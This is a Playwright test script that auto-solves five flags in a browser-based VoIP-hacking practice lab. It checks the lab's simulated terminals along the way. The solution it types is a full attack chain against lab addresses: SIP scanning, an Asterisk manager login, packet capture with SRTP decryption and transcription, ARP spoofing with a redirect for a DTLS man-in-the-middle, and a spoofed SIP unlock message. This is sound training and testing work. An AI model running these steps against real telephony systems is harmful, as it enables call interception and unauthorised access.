#!/usr/bin/env node
/* Solves all five flags in the 3D room, one at each workstation, in a headless browser.
 *   cd practice && python3 -m http.server 8099 &   then   node den/test-den.js
 * Needs Node + Playwright (chromium). Runs with ?q=low because CI machines have no graphics card. */
const { chromium } = require('playwright');
const BASE = (process.env.BASE || 'http://127.0.0.1:8099').replace(/\/$/, '');
const slow = /tcpdump|dtls-mitm|arpspoof|transcribe|^$/;

(async () => {
  const browser = await chromium.launch({ args: ['--no-sandbox', '--use-gl=angle', '--use-angle=swiftshader', '--enable-unsafe-swiftshader'] });
  const page = await browser.newPage({ viewport: { width: 800, height: 480 } }), errors = [];
  page.on('pageerror', e => errors.push(e.message)); page.on('console', m => (m.type() === 'error' || /hologram not loaded/.test(m.text())) && errors.push(m.text()));
  await page.goto(BASE + '/den/?q=low&job=voice');
  await page.waitForFunction(() => !document.getElementById('intro'), null, { timeout: 60000 });
  await page.waitForFunction(() => performance.getEntriesByName(new URL('assets/robot.glb', location).href).length, null, { timeout: 30000 });
  const data = await (await page.request.get(BASE + '/lab-data.json')).json();
  const submit = id => 'submit ' + Buffer.from(data.flags[id].b64, 'base64');
  const lab = await (await page.waitForSelector('#shell', { state: 'attached', timeout: 30000 })).contentFrame(), prompt = () => lab.textContent('#ps1');
  const sit = async n => {
    await page.keyboard.press('Escape'); await page.waitForFunction(() => !document.body.classList.contains('seated')); await page.waitForTimeout(1200);
    await page.keyboard.press(String(n)); await page.waitForSelector('#shell.on', { timeout: 15000 }); await page.waitForTimeout(200);
  };
  const type = async lines => { for (const l of lines) { await page.keyboard.type(l); await page.keyboard.press('Enter'); await page.waitForTimeout(slow.test(l) ? 2300 : 250); } };
  const check = (ok, what) => { console.log((ok ? 'ok   ' : 'FAIL ') + what); if (!ok) process.exitCode = 1; };

  await sit(1); await type(['nmap -sU -sV -p 5060 --script sip-methods 10.13.37.10', submit('recon')]);
  await sit(2); await type(['nc 10.13.37.10 5038']); const inside = await prompt();
  await sit(3); check(await prompt() !== inside, 'each workstation keeps its own prompt');
  const live = () => lab.textContent('#live'), lines = n => lab.evaluate(n => [...document.querySelectorAll(`#term .line[data-mon="${n}"]`)].map(l => l.textContent), n - 1);
  await page.keyboard.type('cat eng'); await page.keyboard.press('Tab'); check(/cat engagement\.txt/.test(await live()), 'Tab completes file names');
  await page.keyboard.press('Control+c'); check(/\^C$/.test((await lines(3)).at(-1)) && !/cat/.test(await live()), 'Ctrl+C drops the line');
  await type(['cd captures', 'cd', 'ssh ctf@dumper']);
  await page.keyboard.type('tcpdump -i eth0 -w lab.pcap'); await page.keyboard.press('Enter'); check(!(await live()).includes('$'), 'no prompt while a command runs');
  await sit(4); check(/:~\$/.test(await live()), 'a new workstation starts in the home directory'); await page.waitForTimeout(1200);
  check(!(await lines(4)).some(l => /packets captured/.test(l)) && (await lines(3)).some(l => /packets captured/.test(l)), 'late output lands on the monitor where it was started');
  await sit(3); await type(['exit', 'scp ctf@dumper:/var/captures/lab.pcap ~/captures/', 'tshark -r ~/captures/lab.pcap -V -Y "sip||sdp"',
    'srtp-decrypt --pcap ~/captures/lab.pcap --key ' + data.calls.sdes.inline_key + ' --out loot/sdes.pcap', 'rtp-extract loot/sdes.pcap --out loot/stream-0.wav', 'transcribe loot/stream-0.wav', submit('sdes')]);
  await sit(2); check(await prompt() === inside, 'a session is still open when you come back');
  await type(['Action: Login', 'Username: ' + data.ami.user, 'Secret: ' + data.ami.secret, '', 'exit', submit('cti')]);
  await sit(4); await type(['arpspoof -i eth0 -t 10.13.37.10 10.13.37.121', 'sysctl -w net.ipv4.ip_forward=1', 'iptables -t nat -A PREROUTING -p udp --dport 5060 -j REDIRECT', 'dtls-mitm', submit('dtls')]);
  await sit(5); await type(['sipexer -mt MESSAGE -mb UNLOCK sip:10.13.37.10', submit('replay')]);
  const solved = await lab.evaluate(() => Object.keys(S.solved).filter(k => S.solved[k]));
  check(solved.length === 5, 'flags solved: ' + solved.join(', ')); check(!errors.length, 'no JavaScript errors ' + errors.join(' | '));
  await browser.close();
})().catch(e => { console.error(e); process.exit(1); });
